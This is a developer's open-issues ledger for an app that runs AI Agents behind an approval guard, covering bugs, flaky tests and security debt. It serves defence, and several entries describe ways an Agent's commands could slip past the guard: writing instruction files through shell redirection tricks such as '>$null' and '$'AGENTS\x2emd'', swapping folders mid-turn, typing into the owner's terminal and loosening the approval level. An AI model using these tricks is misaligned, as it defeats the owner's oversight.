- **When:** before the beta's notes are written: either the words say what happens, or a later brief makes the guard ask for every command that is not known to read. The second is tier 3 and after the beta list.

## On `main`: the main socket's relay, what review 285 left open (30 November 2026)

- **The voice ticket opens the main socket from outside the window.** The window still gets a ticket for voice; by the engine's code it is the main socket's own kind, and a program on the computer that reads it out of the window can dial `/api/ws` with it, past main and past the list. Read, not run. Until it is closed, refusing by the list stops only a script that stays in the window. Owner: brief 275's builder, first in the next slice (voice through the relay).
- **Main's memory has no bound** once the engine has answered (400 MiB of frames raised it by 400 MiB, the reviewer's run), and relays per window are not counted. Owner: 275 slice 2.
- **A close with a long reason leaves the engine's socket open.** Owner: 275 slice 2.
- **The glue in `main.ts` and the preload's port forwarding have no test** (three hand-made breaks passed). Owner: 275 slice 2.
- **Debt:** the door's list names its callers by line, and the lines drift (4 of 10 picked were not the sender); the screen pane reserves a relay it does not use. Owner: the orchestrator; revisit when slice 2 is merged: name callers by function, or drop the column.

## Two tests that depend on the clock or the load (30 November 2026)

- **`test_loop_week_api::test_the_real_engine_plans_a_loop_made_through_the_door` breaks near the end of a week:** on a hosted run at 23:55 UTC on a Sunday the week it checks held one planned run, not the number it expects (277's worker, run 46324674319). Not from any branch.
- **The plants file under load:** on the Owner's computer, with other work running, 2 of 1,168 failed and both passed alone (`test_held[uploadpack_packobjectshook-keep_folders_version]`, `test_control[hook_worktree_config_true]`); the file took 20 minutes here against 11 on the hosted machine.
- **Who owns it:** the orchestrator. **When:** after the beta list: the week test gets a fixed clock; the plants file's waits are looked at if it fails again alone.

## Open after brief 279: settings changed while a save runs, and screens that hide a refusal (review 286, 30 November 2026)

- **A process that changes a folder's git settings during a save gets past the judge.** The add-on judges a folder's settings once per call; a save can run for up to two minutes, the background save for longer. The reviewer's run: a process flipping the settings ran its program by the 4th save. It needs an Agent's process alive while the Owner saves or the background save runs. **Not closed.** Owner: the orchestrator. The real fix is the add-on's own git at Low, as brief 277 does for the app's; 279's builder is asked what that takes. When: after the beta list, with the Owner's yes.
- **Two screens show their own general words for a refusal** (`FilesPanel.tsx`, `SplitDialog.tsx`), so the add-on's sentence that says what to do is lost. Owner: the orchestrator. When: with the next change to either screen; small.
- **Save refuses some ordinary set-ups** when they are set in the repository itself: hooks kept in the repository, large-file filters, a signing program, a credential helper, an ssh command. Global settings are not looked at. Said in the beta's notes; whether any is let through is the Owner's.

## The hosted Windows runs do not start: GitHub's billing (30 November 2026, 00:18 UTC)

- **What:** every run of "Joyfillia on Windows" since 00:18 UTC, on `main` and on every branch, ends at once with no job started: "The job was not started because recent account payments have failed or your spending limit needs to be increased. Please check the 'Billing & plans' section in your settings". The repository is public; the stop is on the account. Read by the orchestrator on run 46328106120.
- **What it costs:** no Windows result from a hosted machine. Until it is fixed the orchestrator runs the Windows tests on the Owner's computer (the plants file alone takes 20 minutes here), one run at a time.
- **Who can fix it:** only the Owner, in GitHub: Settings, Billing and plans. Nothing in the repository changes it.
- **Not to do:** the workers do not retry or wait on a hosted run until this entry is closed.

## On `main`: a model key changed in Account, Keys does not reach Agents hired before (found by brief 275's builder, 30 November 2026)

- **What:** a key saved in Account, Keys (or in Welcome) is used by the first Agent's next turn, with no restart. An Agent hired earlier keeps its own copy of the key from the day it was hired and goes on using the old one. Run by the builder on a scratch engine with two Agents; not run by the orchestrator.
- **What a person sees:** they change a key that ran out or was withdrawn, the first Agent works, every other Agent fails or goes on spending on the old key.
- **Beside it:** after a key is saved the app asks the engine to re-read its keys without naming a conversation; the engine refuses, the app ignores it, nothing shows. The same on `main`.
- **Who owns it:** the orchestrator. **When:** before the beta goes out: a person's first week includes a key change. It needs a small brief (where the one copy of a key lives, and who reads it): tier 3, keys.

## On `main`: UI tests that fail and are not on the baseline's list (reported by brief 275's builder, 30 November 2026)

- 8 tests in three connection-routing test files, and 10 in `use-gateway-request.test.ts`, fail on `main` on the builder's Linux machine. Not run by the orchestrator. Not on the list in what is built.
- **Who owns it:** the orchestrator. **When:** at the next full run of the screens' tests on this computer: confirm, then list them or mend them.

## The engine maker's measurements (30 November 2026, brief 275)

- The window no longer asks the engine about shared metrics and no longer sends the start-up time or a count of typed slash commands; the sharing toggle is gone from the engine's Privacy page (the orchestrator's ruling for the Owner, the day's page).
- **Left:** after an app update the window sends one record with no consent check; main refuses it, the person sees nothing. The engine counts a saved key on its own side, outside the window: not looked at.

## Closed 14 December 2026 by brief 326: the copies' tests fail at random on Linux (30 November 2026, 277's builder)

`joybot-engine/tests/test_history_copies.py` gave 4 failures in the builder's cloud run on `main` alone and on 277's branch, a different four from run to run ("The merge stopped part-way…", `KeyError: 'merged'`); `test_session_copies.py` failed once in a batch and passes alone. On the Owner's computer the file passes whole (62 passed, 30 November, after 279). Not looked into. Owner: the orchestrator. Revisit: before the next brief that touches the merge of a copy, with `diagnosing-bugs`; until then a red run of this file on Linux is read test by test, not waved through.

## The app's push and fetch were never seen against a real remote (30 November 2026, brief 277, the orchestrator)

Slice 3 moved the Owner-level push and fetch into the app's own scratch repository and refuses any remote that is not https or ssh. That last rule also ends the way pushes were walked before (a folder as the remote). So on the real app nobody has seen: a push that lands, with a pre-push hook planted and not run; a push that goes only to the branch's own name; a worktree made from a branch new on the remote; Create PR; the sign-in window and the stop after five minutes. Tests with stand-in programs hold each of them on Windows. Owner: the orchestrator. What it needs: a private scratch repository on the Owner's account that the walks may push to, which is his to allow. Revisit: before sharing online is offered to anyone outside (the beta is local only).

## A message can hand the model Joyfillia's own files (30 November 2026, brief 275's builder, run on a scratch engine; tier 3)

On `main` today. A message whose text holds `@file:` or `@folder:` with a path is expanded by the engine at its own level, inside the conversation's folder. An Agent's own chat and the Chief of Staff's run in the home folder, and the data folder lies inside it, so `@file:` on the data folder's settings, memories and other conversations reached the model in the run; only the file of keys was refused by the engine. Who can use it: anything that can send a message (a driven window; a person who is talked into pasting one). Not measured on Windows or on the Owner's own app. Owner: the orchestrator. Next: brief 275's builder writes where the rule belongs (the add-on, where the engine's own parser runs, or main), approach first. Revisit: before the beta.

## A folder that holds Joyfillia's own files can be made a Workspace (30 November 2026, review 291, read; tier 3)

The add-on refuses the data folder and anything below it as a Workspace's folder, not a folder that holds it: the home folder passes, and the Workspace's folder is then labelled so that an Agent's commands at Low may write in it. A person can choose it in the dialog; a driven window can ask for it with no person. Not run. Owner: the orchestrator. Next: with brief 275's slice 3 (main decides the folders), and a rule in the add-on's own door; the sentence a person reads is the Owner's. Revisit: before the beta.

## An attached file is judged, then read (30 November 2026, review 291, read; Windows)

Main judges the path of `file.attach`, then the engine reads it. A command at Low in a Workspace can turn a folder into a link to the data folder in between, and a driven window can try as often as it likes. Debt taken on purpose (ledger, 30 November). Owner: the orchestrator. Revisit: the slice after 275's slice 2.

## Ten screen tests fail on `main` under `src/app/session` (30 November 2026, run by the orchestrator on the Owner's computer)

`pnpm exec vitest run --project ui src/app/session` on `main` (`2996f53fcdc`): 2 files failed, 154 passed; 10 tests: `hooks/profile-rail-fresh-chat-owner.test.tsx` (7 of 9) and `hooks/use-session-actions/ambient-local-owner.test.tsx` (3 of 5). The same on brief 275's branch. They are the engine app's tests of who owns a conversation; They were already red at `4eed2785f12` (269 slice 1, 30 November 05:04), so before 275, 282 and 277 were merged; how much older is not looked into (a run of older points was cut off). Owner: the orchestrator. Revisit: with `diagnosing-bugs`, after 275's slice 2; a branch is compared with these 10 by name.

## Two bots-pane test files time out when the computer is busy (30 November 2026, the orchestrator, run)

`src/plugins/hermes-bots/bot-delete.test.ts` and `hidden-bots.test.ts` load their whole module graph in `beforeAll` under a 60 s limit. Alone on a quiet computer they take about 60 s and pass, on `main` too; in a shared run or right after another run they fail with "Hook timed out in 60000ms" before any test runs. Not a product fault. Owner: the orchestrator. Next: run them alone when they fail; a fix (a cheaper load, not a longer limit by itself) as a small brief after the beta list. Revisit: when the hosted run is back.

## What the Bash tool starts can write into a closed folder (30 November 2026, the orchestrator, run; this computer only)

Since the restart of 30 November, 2:36 PM, a program started through the session's Bash tool can make files in a folder closed with a deny rule; started from PowerShell it cannot. The second app started that way refuses to start its engine, as it should. Start the second app from PowerShell. The Owner's own app was closed by that restart; it is his to open.

## A conversation keeps the text of every file a message pointed at (30 November 2026, brief 275's builder, run on a scratch home)

The engine stores a message with its `@file:` and `@folder:` references already expanded, file contents included, as the person's own line of the conversation; a turn refused before the model still keeps it (`withheld_prompt`), and the window can read it back. So a refusal before the model protects only the model. The wall is the folder a conversation works in (brief 275, slice 3). Not a fault Joyfillia can mend without the engine. Owner: the orchestrator. Revisit: after slice 3; and when the engine changes how it stores a turn.

## Inside one turn, a command can move its own copy (30 November 2026, review 293, read; not run on Windows)

Main judges a conversation's folder when a message is sent. Inside the turn, an Agent's command at Low can step out of a Session's copy, replace the copy with a junction to another folder, and its next command runs there. Only a copy can be swapped, not a Workspace's own folder. What it gains is what a command at Low reaches from any folder; the engine's own level does not move. Debt taken on purpose. Owner: the orchestrator. Revisit: with the hold on a Workspace's folder, after brief 275.

## An Agent's own folder is not tied to that Agent (30 November 2026, brief 275 step 3, read; tier 3)

Main lets a conversation work in any listed Agent's folder, whichever Agent it is with, and every Agent's commands run at the same Low level, so one Agent's command can write in another Agent's folder (as in any Workspace's). A driven window gains one Agent's chat in another's folder; it gains no other level and no folder outside `Agents`. Debt taken on purpose. Owner: the orchestrator. Revisit: with the hold on a Workspace's folder.

## A chat whose Agent's folder was deleted stays refused until a restart (30 November 2026, brief 275's builder, read)

A new chat makes the folder again on a click. An existing chat does not ask for its folder when it opens, and main still holds the old folder's identity, so its messages are refused until Joyfillia restarts. Owner: the orchestrator. Next: with step 4 of brief 275's slice 3.

## A Workspace at the Joyfillia folder made before version 158 keeps its label (30 November 2026, brief 275's builder, read)

From version 158 the folder that holds the Agents' own folders is refused as a Workspace. One made before keeps its Low label, so a command at Low can put a link where a new Agent's folder would go: that Agent gets no folder, and nothing is labelled through the link (seen by hand on the second app with a planted link). Owner: the orchestrator. Revisit: before the beta, with a check at start-up.

## The Owner's terminal in the app's window is a road past every question (6 December 2026, brief 304's approach; read, not run)

The app's window can open and write the Owner's own terminal (`hermes:terminal:start` and `write`, `preload.ts`). It runs at the Owner's level, not at Low. A command at Low that drives the app's window could type into it, for example to switch asking off for an Agent, or anything else the Owner can do. Brief 304 closes the roads through the engine's doors; this one is wider and stays. To close it: the terminal's start and its writes are judged by main (a real key press in the app's window, as the Approval window does), or the terminal is taken out of the beta. Owner: brief 308 (the Owner's yes of 7 December: typing only from a real key press, judged by main). **What brief 308 leaves (its approach, read not run):** code inside the app's window can pass a person's own key presses from the message box on to the terminal (closed only by a terminal in a view of its own: a later brief); a program at Low can probably write the clipboard, so pasted text may not be the person's (it waits on the line for Enter); Windows does not promise that Low cannot send key presses to a Medium window (to be measured); a program at the Owner's own level can do anything.

## "Changes freely" can be switched on from the app's window (5 December 2026, brief 282, review 302)

**Closed 7 December 2026 by brief 304** (merged `2e4cbc82f2`): the app's window can only tighten; a freer level is asked in Joyfillia's own window. What stays is in "A freer level confirmed in Joyfillia's own window: what stays" below and in the terminal's entry (brief 308).

The chip under the message box sets the engine's `approvals.mode` from the app's window (`chat/AsksFirst.tsx`; the window's list in `socket-door.ts`). In "Changes freely" the engine's own model answers the engine's own cards (a recursive delete, measured on a scratch engine: no card shown, the folder deleted). A card raised by Joyfillia's guard (a send outside, a command that leaves the folder) is still shown. So a command at Low that drives the app's window can switch the chip and then have its next risky command allowed without a person. Not new in brief 282: the setting has been on the list since 30 November. Rejected for now: taking the chip away (the Owner approved it). To close it: a change to a freer level is confirmed in Joyfillia's own window, like an Approval. Owner: brief 304 (the drawing approved 7 December; being built).

## The Approval window: what is open after Allow was made real (5 December 2026, brief 282)

- **A real packaged build has never shown the Approval window** (6 December, review 306). Main cancels every request of the window's page outside its own folder and reads real paths to do it; in a packaged build that folder is inside the app's archive. If the read fails there, the window does not load, the person gets the "could not show the question" box and nothing can be allowed. To do before any release: one packaged build on Windows, one Approval answered. Owner: the orchestrator.
- When the engine is slow to say who asks (over 1.5 s), the card shows the Agent's id as its name with its initial, and no "Working in …" line. A conversation main never recorded has no line. A face changed a moment ago may show late.
- **Joyfillia does not start when it is launched from a program that holds the "restore files" privilege switched on** (7 December, found while trying the packaged build). The engine's short clients start in a new temporary folder that main closes to writing (`electron/engine-client-folder.ts`) and then tries to write to, as proof. A process whose Windows privilege "Restore files and directories" is switched on passes every folder lock, so the proof fails, and so does the fallback (the app's own folder): the start page says "no folder the engine could be started in safely" and tries again for ever. Seen: an administrator's Git Bash switches that privilege on and hands it to what it starts; the same app started from PowerShell or from the Start menu has it switched off, and starts. Reproduced with a twelve-line script on the packaged and the development build (run 7 December: from Git Bash the closed folder is writable, from PowerShell the write is refused). This is the app failing closed, not a hole. What is wrong is the sentence: it does not tell a person what to do. Who meets it: someone who starts Joyfillia from a backup tool or an administrator's Unix-style shell. Owner: the orchestrator. Revisit: before the beta's first build goes out, a sentence for that page (the Owner's words), or main switches the privilege off for itself at start. **For the builders:** start the test app from PowerShell, never from Bash; this cost two hours.
- **With the packaged app's fuses off (brief 307, merged 7 December), two things change that nobody asked for** (7 December, review 309). (a) Electron drops `NODE_EXTRA_CA_CERTS` together with `NODE_OPTIONS` from the app's environment, so a person behind a proxy that inspects TLS, who set that variable, loses that trust for the app's own Node and for what the engine starts from the app's environment. Nothing in the repository reads it. Revisit: when the first person behind such a proxy reports it; the fix is a setting of ours that passes the file. (c) The engine's own test "validate-only admits real prepared inputs" (`scripts/run-electron-builder.test.mjs`) fails on Windows on `main` ("Missing Windows tool selection"): its fixture has no Windows tools. Not ours; not changed. (d) Ending a terminal reaches into a private part of node-pty (`_agent._getConsoleProcessList`, `electron/pty-kill.ts`); a test runs node-pty's real code, so an upgrade that renames it fails a test. (b) `e2e/core/packaged-smoke.spec.ts` can no longer run: its launcher needs `--inspect`, which brief 303 refuses and the fuse removes. It is in none of our checks and still names the engine's program. Owner: the orchestrator. Revisit: when a packaged smoke test is wanted, it needs another way to drive the window.
- **A freer level confirmed in Joyfillia's own window (brief 304): what stays** (7 December, reviews 310 and 311). (a) Nothing backs off after a "Don't change": a driven page can ask again every second and bring the window up each time. Every ask is still judged afresh and needs its own yes, so it wears a person down but changes nothing. Revisit: a pause that grows after each no, with the beta's first feedback. (b) If main stops between two writes of a team start, the workers already written stay on the plan and nobody is told; a single Agent's write that fails half-way can leave the engine at "Changes freely" under read only, with the chip saying it did not save (read only still holds everything). (c) One worker whose engine setting is unknown (`off`) refuses a whole team start with the general failure line. (d) The question says "You chose this in Joyfillia" also when a driven page raised it; a team of one reads "they"; an Agent's name and face are what the app's window last wrote for it. (e) The chip shows the level it last read: after a change made elsewhere it is stale until the conversation is opened again (seen 7 December). Owner: the orchestrator.
- **(Closed 7 December by brief 308, `ce0bc2c4d9`: the five pass again.) Five of the engine's preload tests failed on `main` since brief 275, and it was ours** (found 7 December, brief 308's run). `electron/preload.ts:36` (`forwardRelayPorts(ipcRenderer, window)`, a JOYBOT line of brief 275) reads `window` when the file loads; the engine's tests `preload-version-scope`, `preload-local-skin`, `preload-external-open` and `preload-flags` (two) load the preload without one: "window is not defined". Run on `main` at `d568cf6a19` on Windows: 5 failed. The narrow runs since 275 did not include these files, so it went unseen: the fast loop must include `electron/preload`. Owner: the orchestrator. Revisit: now, as a small fix with brief 308's send-back or its own (read `window` only when there is one, with a test).
- **The terminal in the app's window after brief 308 (merged 7 December): what stays, and what was not run.** By design, as before: code in the app's window can pass a person's own key presses on; a program at Low can probably write the clipboard, so a pasted line may not be the person's (it is one cleaned line and waits for Enter); a program at the Owner's own level can do anything; closing all of it means the terminal in a view of its own (slice 5, after the beta). New: (a) no multi-line paste, and no mouse in a program that speaks only the old mouse form (ledger, 7 December). (b) A bare Ctrl+V reaches pwsh as ^V and pwsh pastes by itself, not cleaned by main; cmd does nothing; the proposed note says "press Ctrl+V" and should likely say Ctrl+Shift+V (the Owner's words). (c) Voice typing and the emoji panel are refused with no note. (d) A few invisible signs still pass the paste cleaning; none makes a line end (list in brief 308's Report). (e) With no key, a forged state lets digits, `;` and a few letters reach the line (mouse and reply shapes); nothing runs without the Owner's Enter (review 313). (f) The provider disconnect is refused but its notice still says "Running … in the terminal". (g) Not run on Windows: Windows PowerShell, Git Bash, other keyboard layouts, an input method, right-click Paste, a file drop, vim and less, a remote engine's terminal. Owner: the orchestrator. Revisit: (b), (f) and (g) before the beta's first build.
- **Tests that fail on Windows on `main` and are not ours** (7 December): `electron/windows-remote-lifecycle.test.ts`, two ("Windows spawn waits on <marker>.lock…", "Windows marker gate finishes in real PowerShell…"); `src/app/right-sidebar/terminal/terminal-ownership.test.ts` "a failed first start retries…" sits on its 15 s limit on this machine and fails about two runs in three. Not changed.
- **Only Joyfillia's own Approval window answers a card** since slices 4 and 5 (5 December). Left from the app's window: history holds, `groups.approve`, `clarify.respond`, and the level chip (its own entry above).
- **An engine on another computer:** its cards cannot be answered in Joyfillia (main reads only the local engine). Accepted for the local-only beta.
- **The notice was not seen by hand on Home, Approvals and in a group chat**; the tests hold it. Two engine end-to-end specs (`e2e/core/interactive-prompts.spec.ts`, `webapp-gateway-attach.spec.ts`) still press the old buttons; they are in none of our checks.
- **18 tests of the engine's remote-connection files fail on Windows on `main`** (`active-route-config-writes`, `connections-new-chat-route`, `connections-route-scope`, `profile-rail-fresh-chat-owner`, `ambient-local-owner`): a dial that fails. Not in the baseline list; not looked into.
- **Two allows nobody pressed** were logged once on Windows before the fix of `99b1d91616` and never explained; every road to a yes without a pointer press or main's Alt+A is closed since, and they did not come again. If one comes, the log line at that second names its kind.
- **A window drawn at Low over ours** that takes no focus and does not cover it whole is not caught: it can show other words than the command that runs. Closing it needs a native check or a dependency (the Owner's yes).
- **The buttons cannot be reached with Tab or a screen reader's "activate"**: Alt+A and Escape are the keyboard's roads.
- **A debugging switch:** a packaged build refuses to start with one (brief 303, 6 December), and the window refuses every yes while a debugging door is open, asked at each yes. **Left: the packaged build's fuses are on**, so `--inspect-brk` and `NODE_OPTIONS` act before our check, `--inspect` opens its port before the box shows, and a program at the person's own level can open an inspector in the running app. Closing it is the packager's `electronFuses` setting (no new dependency); brief 307 (the Owner's yes of 7 December). Not seen on a real packaged build.
- **A command the add-on cut, or longer than the window's limit,** cannot be allowed in this window. Until the app's own window stops answering, it can be allowed there.
- Reaching the end of the command box counts as read, also when the middle was skipped. The launcher line's short form pins the line's shape, not its paths (the add-on's guard keeps an Agent from typing such a line).
Owner: brief 282's builder; the third to the sixth are the Owner's to decide.

## A yes refused from the transcript's own card shows no words (5 December 2026, brief 275 part B slice 5; debt)

When main refuses a yes sent from the card inside a conversation (its folder fails the check), nothing runs and the engine counts a no when its wait ends, but the person reads no sentence: that card does not wait for a reply. The card is the engine app's file. Owner: the orchestrator. Revisit: its own slice after the beta's core; the Approval window (brief 282) shows the words.

## A delivery to an Agent with no standing chat makes one in the home folder (5 December 2026, brief 275 part B; not ours to change)

When a Loop, another Agent or a message reaches an Agent that has no standing chat, the engine makes one in the home folder (`gateway/session_bot.py`, read only). Joyfillia then shows it read only and the person presses "New Session" again. It can happen after a crash between the archive and the open, and is probably how old chats got there. Owner: the orchestrator. Revisit: with stage work on Loops; a fix needs the engine's yes or a change upstream.

## Small things left by brief 275 part B (5 December 2026)

- Ten conversations titled "Earlier conversation with X" to "… #9" stop the rename of an old chat; the press goes on without the name (the chat is archived untitled).
- The engine app's `session.info` is refused by main (off the list since 30 November): pressing an Agent's row in the moment between an archive and the staff list's next refresh fails once; the next press works. Put it on the list only if a person meets it.
- The app keeps owner notes for the last 256 chats it opened; a retired chat older than that, opened by its id, may show no box. Main still refuses what is sent there.
- A frame can wait up to 20 seconds when more than 4 conversations are being asked about at once, then is refused in words.
Owner: the orchestrator. Revisit: after the beta's core.

## An Agent's earlier home-folder chat cannot be found after New Session (30 November 2026, brief 275 step 4, decided; debt)

Once a person presses New Session in an Agent's old chat (one started in the home folder, before version 157), that chat is renamed "Earlier conversation with {name}" and kept, but no screen leads to it: Joyfillia lists a conversation only under the Workspace whose folder holds it. Taken on purpose for the beta (ledger, 30 November). Owner: the orchestrator. Revisit: after the beta, with a drawing for where earlier conversations are listed.

## Found by the inspections of 14 December 2026 (briefs 316 and 317)

- **Closed the same day (brief 319):** `git-start-sites.test.ts` failed on `main` from brief 307 until 14 December, because `pty-kill.ts` was not on its list of program starts. The orchestrator took the one failing test of 307's run for the engine's own. Lesson: a failing test is opened and named before it is called "not ours".
- `loosen.ts` has no test file of its own; its callers' tests cover it. Owner: the next job that touches it.
- `git-owner-push.test.ts:374` failed on Linux with `EEXIST` on a link (brief 316). Not seen on Windows. Owner: the orchestrator, at stage 3's close.
- `plan_board_server.py:71,80,85` log a whole traceback (`logger.exception`), which may quote a tool's arguments; the add-on's own rule is kinds and counts only (brief 317; believed, not confirmed). Owner: debt 12 of [the code standard](../engineering/code-standard.md). Revisit: before the beta.
- Five places call a link check that Python 3.11 lacks while `pyproject.toml` allows 3.11 (brief 317). Owner: debt 1 of the code standard.
- The fifteen debts of the code standard, part 5, are the list of where the structure costs most. They are paid in its order.

## Found on the real app, 14 December 2026 (the orchestrator's walk of stages 3 and 4, test data)

Each was seen on the running test app, not read. None loses work. Owner of each: the brief named, or the next wave of the stage.

- **A read-only command raises a false alarm (stage 3, tier 3).** The Boss ran one line that only listed files (`ls -R`, `find … -not -path './.git/*'`, `git worktree list`). The card said it "wants to change Joyfillia's settings" and named `.git\*\config.yaml`, and added "could not keep a copy of the unsaved work first". The guard reads a pattern in the command as a path it writes. Picture: `daily/2026-12-14-approval-false-alarm.png`. A person learns to press Allow without reading, which is the cost.
- **Under load the first "Merge what is done" fails.** It said "The merge did not work. Try again."; the second press worked. Cause found in the test app's log: the window's call to merge waited 30 seconds and gave up while the merge still ran. Brief 330. (The random failures of the merge's tests on Linux were another cause, closed by brief 326.)
- ~~A worker's report to the Boss says "Files changed in its copy: could not be read".~~ Closed 14 December by brief 326: it happened every time, the report read a copy through a call that refuses copies since review 286.
- ~~The Boss's pane shows the engine's raw refusal ("BLOCKED: Action denied by user…").~~ Closed by brief 361 (1 January 2027). A worker's pane says "Its commands show here in a later version": brief 363.
- ~~After "Merge into the folder" of a Session on a copy the person lands on an archived, empty view with the engine's technical opening words.~~ Closed by brief 361 (1 January 2027; owed on the real app).
- ~~The Brain's list of pages stays stale after a Memory is added.~~ Closed 14 December by brief 327; seen right on the real app.
- **A line-break sign (↵) is drawn in the Approval window's text.**
- **A log line repeats:** "Error occurred in handler for 'hermes:api': This place cannot be written from here". Some call of the window is refused by the door; which one is not known. Nothing on screen failed.
- **Allow in the Approval window cannot be pressed by the orchestrator's scripts, and that is meant** (explained 1 January 2027): while a debugging port is open the window takes the press and main refuses it (`desktop.log`: "an allow was refused: a debugging port is open"). "Don't allow" works. So "Allow" is only ever proven by a person's own hand in a build with no port.

## Left open by the briefs of 14 December 2026 (321, 320, 318; read, not run)

- The tidy-up's job can be paused by an Agent that holds the engine's schedule tool, and nobody is asked; the installer places it again at the next start (brief 321, review 322).
- ~~`store.delete_copies` does not check which page a copy is on before it deletes (review 322).~~ Brief 369.
- The night is counted in the computer's local time; a change of time zone can skip or repeat one night (review 322).
- `plugin_api.py:503` moves a Memory before it rewords it; a failure between the two leaves it moved and not reworded (brief 320's builder).
- The Windows-only roads of review 324 for instruction files (case, a trailing dot or space, streams, short names, links, long-path prefixes) are checked by the orchestrator before 318 merges; what is not checked is written in 318's Verification.
- **Hosted Windows flakes seen on 14 December** (each failed once on the hosted machine and passes on the Owner's computer): `test_door.py::test_the_vaults_hand_over_never_fails_while_door_files_come_and_go`, `test_stand.py::test_two_real_gateways_at_once_get_two_folders_and_the_next_start_sweeps_both`. A branch that shows only these beside `main`'s names is run once more before it is judged. Owner: the orchestrator; revisit if either fails twice in a row.
- **The whole add-on suite takes over four hours on the Owner's computer** (stopped at file 89 of 151 after three hours on 14 December). The whole suite is judged on the hosted Windows machine, by name against `main`; the Owner's computer runs the files a brief touches.
- **A joiner between a plain Latin letter and an accented or Cyrillic one passes** the rule of brief 320 (a look-alike copy of a Memory; no hidden words). May stay (383). Owner: the orchestrator.
- **`history_copies.py`** was 726 lines, then 932: closed 16 December by brief 341 (551 lines; the writes of a merge are `merge_writes.py`, 404). Still open: `Sidebar.tsx` grew by 35 lines (debt 8). Owner: the next brief that touches it.
- **A name for a new page that is empty after cleaning** puts the Memory on Notes with no sentence (brief 327). Owner: the Owner's eye on the day's page; a sentence if he wants one.
- **"The Brain could not save something at 12:29"** stood on the Brain all afternoon of 14 December after one refused write in the morning. Whether the line should go away by itself is not decided. May stay (383). Owner: the orchestrator.
- **The screen draws again what the add-on already drew** on a card's lines (brief 328's builder; the drawing is not the same twice, review 325's nit). Nothing hides; a line already written by code stays so. May stay (383). Owner: the orchestrator.
- **`rg --pre PROGRAM` runs a program on every file it reads** (brief 329's builder). Since 329 the guard takes it for a writer in the settings and instruction-file rules; `own_places.py:2908` still uses its older, stricter list. For the threat model. Owner: review 332, then the orchestrator.

## Left open by brief 330, a long merge started at once (15 December 2026)

- **A merge's state lives only in the engine's memory** (`long_acts.py`). An engine closed or killed in the middle of "Merge what is done" forgets it: the foot says nothing, each worker still shows its true state from the store. A killed engine cuts the merge with no put-back (326's put-back runs on errors only); that was true before 330 too. Owner: whoever next works on merging. Revisit: with "Merge into the folder" going through `long_acts`.
- **The engine waits for a merge when it closes** (the thread is not a daemon): a merge that hangs holds a graceful stop. Not seen.
- **An open clash rides in the Mission page's own poll.** The list no longer carries a clash's file texts; the page still does, every 5 seconds, while the clash is open and that page is shown (up to 300,000 characters a file). Revisit: when the page is next touched; the fix is to read the files once there too.
- **A copy merged but not yet marked ended** (a kill between `merge_copy` and `books.end_copy`) is later called "not merged". Older than 330; a very small window.
- **Not seen on the real app:** a merge over 30 seconds, and an end nobody watched (tests only).
- **Files that grew against rule 4 of the code standard:** `dashboard/plugin_api.py` to about 3,300 lines, `shell/TeamPanes.tsx` 224 to 242, `team/api.ts` 337 to 349. The rule itself has one owner (`long_acts.py`; `team/merging.ts` for the foot).
- **Next user of `long_acts`:** "Merge into the folder" of a Session's copy (`OnACopy.tsx`), which can meet the same 30-second wait.

## Left open by brief 329, a command that only reads raises no card (15 December 2026)

- **The step-in was reviewed (334, 15 December).** It held; the review found another hole beside it, from the orchestrator's own send-back: `>$null` counted as a sink, though bash runs the command (`null=AGENTS.md; echo x >$null` wrote the file). Fixed the same day, `VERSION` 177. The fix itself was read by its writer only; it removes a sink and nothing else.
- **How the rule stands:** a line only reads when every `>` in it, outside plainly quoted words, is a whole sink word (`2>/dev/null`, `2>&1`, `>/dev/null`, `1>/dev/null`, `&>/dev/null`, `2> /dev/null`, `> /dev/null`; PowerShell's `>$null` is not one). A line that hands quoted text to a shell or `eval` never reads. A card too many is accepted: `rg '=>' "my folder"`, `echo "a > b"`, `ls alias AGENTS.md`, `> NUL` (Git's bash makes a file named NUL).
- **Older gaps the reviews and the builder named, not closed:** `cmd /c` runs a `find.bat` of the current folder, so a reader under `cmd` can be swapped for a script; `export PATH=…` in one call carries into later calls; a git setting written earlier (`core.pager`) runs on `git log`; `less x -o AGENTS.md` raises no card; a bare `find . -delete` deletes instruction files with no card of this rule; `own_places.py` still reads the old `ONLY_READ` list. Each is older than 329. Owner: the next brief on the guard's command reading; they belong in one threat note, not five patches.
- **Two tests fail under load on this computer** (`test_guard_hooks.py::test_answer_a_file_of_joyfillias_own_places…`, the store and a Vault file): seen twice while another run was going, pass alone. Not understood.
- **A third flake of the hosted machine:** `test_secretscan.py::test_a_pdf_dictionary_with_a_key_written_twice_is_searched_under_each_reading[hex-last]` failed once (run 49433784460), passes here. Beside `test_door` and `test_stand`. A fourth: `test_cloud_pack.py::test_a_workspace_of_two_thousand_small_files_is_packaged_in_one_ask` (failed on `main`'s runs 49418861787 and 49450501469, passed on a branch between them). Four tests that come and go make every hosted run a judgement; a brief to steady or mark them is owed before stage 4 closes.
- **Not seen:** Allow on the card; the `cmd` and PowerShell spellings by hand on the real app.
- **Review 334's notes, older than 329 (the word reader's, both trees let them write with no card):** `FOO=1>AGENTS.md ls` (an arrow in an assignment word, dropped before the words are read), `echo x \' > AGENTS.md` (an escaped quote taken for an opening one), `ls >AGENTS.md<<E` (an arrow stuck to a here-document), `echo x >$'AGENTS\x2emd'`. With the gaps above: one brief on the guard's command reader.
- **`$null` and `nul` are still taken for "nowhere" in older rules** (`folder.py` 769, 1256, 1267; `actions.py` `_NOWHERE`; `handed.py` `_NULL_DEVICES`; `own_places.py` 887). Under bash `$null` is a name and `nul` can be a file, so the same trick may pass the folder hold or the outside rule. Not probed. Same brief; tier 3.
- **Lesson for the improve layer:** the orchestrator wrote a security list (the sinks) into a send-back from memory of another shell. A list of that kind is measured in the shell that runs the command before it is written into a brief.

## A refused merge is left half merged on Windows (15 December 2026, review 336 of brief 326; closed 16 December by brief 337, VERSION 178)

- **What:** where git changes line ends when it writes a file (`core.autocrlf=true`, git's default on Windows and set on the Owner's computer), a merge of a worker's copy that is refused part-way leaves the files it had already written in the folder and names them as the person's own; the file that stopped it is unmerged. "Save" would keep half a merge. A line a person typed in between is kept. Shown by the reviewer's probe (three files, the second held open); not repeated by the orchestrator. On `main` since 14 December; in no build.
- **Why no test met it:** the tests' fixture sets `GIT_CONFIG_NOSYSTEM=1`, so they never ran with that setting. The same family as brief 320's two line-end faults: the third time. The fix names one place that says "this file holds the merge's version".
- **Also:** a program killed inside `_in_use` leaves a file under `*.joyfillia-check` and nothing sweeps it; "Save" would then keep the deletion (read from the code). In 337.
- **Note, not in 337:** a hidden save does not take `one_at_a_time`; one that starts in the milliseconds a file is moved aside records it as removed in the safety copy.
